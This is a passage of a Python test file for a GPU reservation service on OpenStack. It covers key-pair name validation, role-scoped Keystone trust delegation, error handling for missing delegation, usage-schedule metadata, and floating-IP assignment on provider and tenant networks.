            CreateResidentReservationRequest.model_validate({**body, "note": note})


def test_nova_key_pair_names_with_spaces_are_accepted_but_not_control_characters():
    assert ResidentAccessKey(key_name=" termius by jung ").key_name == "termius by jung"
    for bad in ("bad\nname", " ", "a/b", "x" * 256):
        with pytest.raises(ValidationError):
            ResidentAccessKey(key_name=bad)


class _TrustIdentity:
    def __init__(self, fail=False):
        self.fail = fail
        self.calls = []

    def create_trust(self, **kwargs):
        self.calls.append(kwargs)
        if self.fail:
            raise RuntimeError("keystone refused")
        return SimpleNamespace(id="trust-new")


async def test_resident_delegation_trusts_only_the_creators_member_role(monkeypatch):
    monkeypatch.setattr("app.services.keystone.service_user_id", lambda: "svc-user")
    identity = _TrustIdentity()
    trust = await gpu_resident._create_trust(
        SimpleNamespace(identity=identity), {"roles": ["reader", "member", "project_owner"]}, PROJECT, USER
    )
    assert trust == "trust-new"
    assert identity.calls == [
        {
            "trustor_user_id": USER,
            "trustee_user_id": "svc-user",
            "project_id": PROJECT,
            "roles": [{"name": "member"}],
            "impersonation": True,
            "allow_redelegation": False,
        }
    ]


async def test_resident_delegation_failure_is_a_clear_conflict(monkeypatch):
    monkeypatch.setattr("app.services.keystone.service_user_id", lambda: "svc-user")
    with pytest.raises(HTTPException) as caught:
        await gpu_resident._create_trust(
            SimpleNamespace(identity=_TrustIdentity(fail=True)), {"roles": ["member"]}, PROJECT, USER
        )
    assert (caught.value.status_code, caught.value.detail) == (409, "gpu_resident_delegation_unavailable")


async def test_resident_without_delegation_fails_visibly_instead_of_retrying_forever(store, monkeypatch):
    monkeypatch.setattr(base, "_verify_project_writer", AsyncMock(return_value={"roles": ["member"]}))
    row = await _seed_resident(store, status="pending", instance_id=None, floating_ip=None, trust_id=None)
    await gpu_resident._advance_resident(row, NOW)
    async with store() as session:
        stored = await session.get(GpuResidentInstance, row.resident_id)
    assert (stored.status, stored.last_error_code) == ("error", "gpu_resident_delegation_missing")


async def test_removing_an_undelegated_resident_without_a_vm_still_deletes_it(store):
    row = await _seed_resident(store, status="removing", instance_id=None, floating_ip=None, trust_id=None)
    await gpu_resident._advance_resident(row, NOW)
    async with store() as session:
        assert await session.get(GpuResidentInstance, row.resident_id) is None


def test_resident_usage_schedule_writes_metadata_the_scheduler_can_read():
    from app.services import instance_usage

    flavor = SimpleNamespace(id="flavor-1", extra_specs={})
    metadata, intent = instance_usage.prepare_user_creation(flavor, gpu_resident._resident_usage_schedule())
    metadata[instance_usage.METADATA_PREFIX + "source"] = "gpu-reservation"
    assert intent is None
    assert all(isinstance(value, str) for value in metadata.values())
    schedule = instance_usage.parse_schedule(SimpleNamespace(id="srv-1", metadata=metadata))
    assert (schedule.expiry_action, schedule.reason, schedule.source) == (
        "warn",
        gpu_resident.RESIDENT_USAGE_REASON,
        "gpu-reservation",
    )


def test_worker_gpu_creation_schedule_passes_the_pre_create_check_but_adopted_does_not():
    from app.services import instance_usage

    flavor = SimpleNamespace(id="flavor-1", extra_specs={})
    metadata, _ = instance_usage.prepare_user_creation(flavor, gpu_resident._resident_usage_schedule())
    metadata[instance_usage.METADATA_PREFIX + "source"] = "gpu-reservation"
    instance_usage.require_creation_schedule_current(metadata)
    metadata[instance_usage.METADATA_PREFIX + "source"] = "adopted"
    with pytest.raises(HTTPException) as caught:
        instance_usage.require_creation_schedule_current(metadata)
    assert caught.value.status_code == 422


class _Network:
    def __init__(self, external, ports):
        self.external = external
        self._ports = ports
        self.created = []

    def ports(self, device_id):
        return list(self._ports)

    def get_network(self, network_id):
        return SimpleNamespace(id=network_id, is_router_external=self.external.get(network_id, False))

    def ips(self, port_id):
        return []


def test_resident_on_a_provider_network_is_reached_at_its_fixed_ip_without_a_floating_ip(monkeypatch):
    port = SimpleNamespace(
        id="port-1", network_id="provider", fixed_ips=[{"subnet_id": "s", "ip_address": "172.30.101.4"}]
    )
    network = _Network({"provider": True}, [port])
    monkeypatch.setattr(
        "app.services.neutron.create_floating_ip", lambda *args: (_ for _ in ()).throw(AssertionError("no fip"))
    )
    assert gpu_access._ensure_floating_ip_sync(SimpleNamespace(network=network), "srv-1") == "172.30.101.4"


def test_resident_on_a_tenant_network_without_external_route_still_reports_unavailable(monkeypatch):
    port = SimpleNamespace(id="port-1", network_id="tenant", fixed_ips=[{"subnet_id": "s", "ip_address": "10.0.0.5"}])
    monkeypatch.setattr("app.services.neutron.find_external_network_for_subnets", lambda conn, subnets: None)
    with pytest.raises(RuntimeError):
        gpu_access._ensure_floating_ip_sync(SimpleNamespace(network=_Network({}, [port])), "srv-1")
